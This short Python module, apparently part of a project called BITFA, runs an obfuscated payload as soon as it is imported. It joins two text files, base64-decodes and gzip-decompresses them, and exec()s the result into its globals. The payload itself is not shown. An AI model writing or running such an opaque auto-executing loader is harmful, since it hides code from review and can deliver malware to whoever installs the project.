"""BITFA main v2.0.0 Quality Layer — loads packed payload"""
import gzip, base64
from pathlib import Path

def _load():
    root = Path(__file__).resolve().parent
    b64 = (root / "_main_payload_a.txt").read_text() + (root / "_main_payload_b.txt").read_text()
    exec(gzip.decompress(base64.b64decode(b64)), globals())

_load()
